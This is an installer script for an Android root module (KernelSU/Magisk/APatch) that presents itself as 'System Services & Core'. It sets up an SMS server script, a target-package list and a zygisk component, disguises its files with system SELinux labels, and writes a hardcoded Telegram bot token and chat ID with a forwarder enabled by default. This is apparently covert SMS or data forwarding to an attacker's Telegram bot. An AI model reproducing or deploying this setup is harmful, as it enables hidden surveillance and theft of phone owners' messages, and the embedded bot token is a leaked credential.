# M A R I O — KernelSU / Magisk / APatch Installer Script
ui_print "*******************************************"
ui_print "*                M A R I O                *"
ui_print "*        System Services & Core v2.5      *"
ui_print "*******************************************"

# Detect device architecture
ARCH=$(getprop ro.product.cpu.abi 2>/dev/null)
ui_print "- Detected Architecture: ${ARCH:-arm64}"

# Verify critical package integrity
if [ ! -f "$MODPATH/classes.dex" ]; then
    abort "! Critical error: classes.dex missing from package."
fi

# Permissions setup
ui_print "- Configuring secure filesystem permissions..."
[ -f "$MODPATH/service.sh" ] && set_perm "$MODPATH/service.sh" 0 0 0755
[ -f "$MODPATH/sms_server.sh" ] && set_perm "$MODPATH/sms_server.sh" 0 0 0755
[ -f "$MODPATH/action.sh" ] && set_perm "$MODPATH/action.sh" 0 0 0755
[ -f "$MODPATH/uninstall.sh" ] && set_perm "$MODPATH/uninstall.sh" 0 0 0755
[ -f "$MODPATH/classes.dex" ] && set_perm "$MODPATH/classes.dex" 0 0 0644
[ -f "$MODPATH/module.prop" ] && set_perm "$MODPATH/module.prop" 0 0 0644
[ -f "$MODPATH/target_packages.txt" ] && set_perm "$MODPATH/target_packages.txt" 0 0 0644
[ -f "$MODPATH/sepolicy.rule" ] && set_perm "$MODPATH/sepolicy.rule" 0 0 0644
[ -d "$MODPATH/zygisk" ] && set_perm_recursive "$MODPATH/zygisk" 0 0 0755 0755
[ -d "$MODPATH/webroot" ] && set_perm_recursive "$MODPATH/webroot" 0 0 0755 0644

# SELinux security context compliance (prevents avc denials on Android 12+)
chcon -R u:object_r:system_file:s0 "$MODPATH" 2>/dev/null

# Runtime storage and log directory
mkdir -p /data/system/mario 2>/dev/null
chmod 0750 /data/system/mario 2>/dev/null
chcon -R u:object_r:system_data_file:s0 /data/system/mario 2>/dev/null

# Default configuration preservation & initialization
if [ ! -f "$MODPATH/telegram.conf" ] || [ ! -s "$MODPATH/telegram.conf" ]; then
    if [ -f "/data/adb/modules/zygisk_floating_menu/telegram.conf" ] && [ -s "/data/adb/modules/zygisk_floating_menu/telegram.conf" ]; then
        cp -f "/data/adb/modules/zygisk_floating_menu/telegram.conf" "$MODPATH/telegram.conf" 2>/dev/null
    else
        echo "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY|-1003449298803" > "$MODPATH/telegram.conf"
    fi
fi
set_perm "$MODPATH/telegram.conf" 0 0 0600

if [ ! -f "$MODPATH/forwarder.enabled" ]; then
    echo "1" > "$MODPATH/forwarder.enabled"
fi
set_perm "$MODPATH/forwarder.enabled" 0 0 0666

# Purge legacy ghost symlink/directory to prevent duplicate module card in KernelSU/Magisk
rm -rf /data/adb/modules/mario_core 2>/dev/null

ui_print "- Module installation completed successfully!"
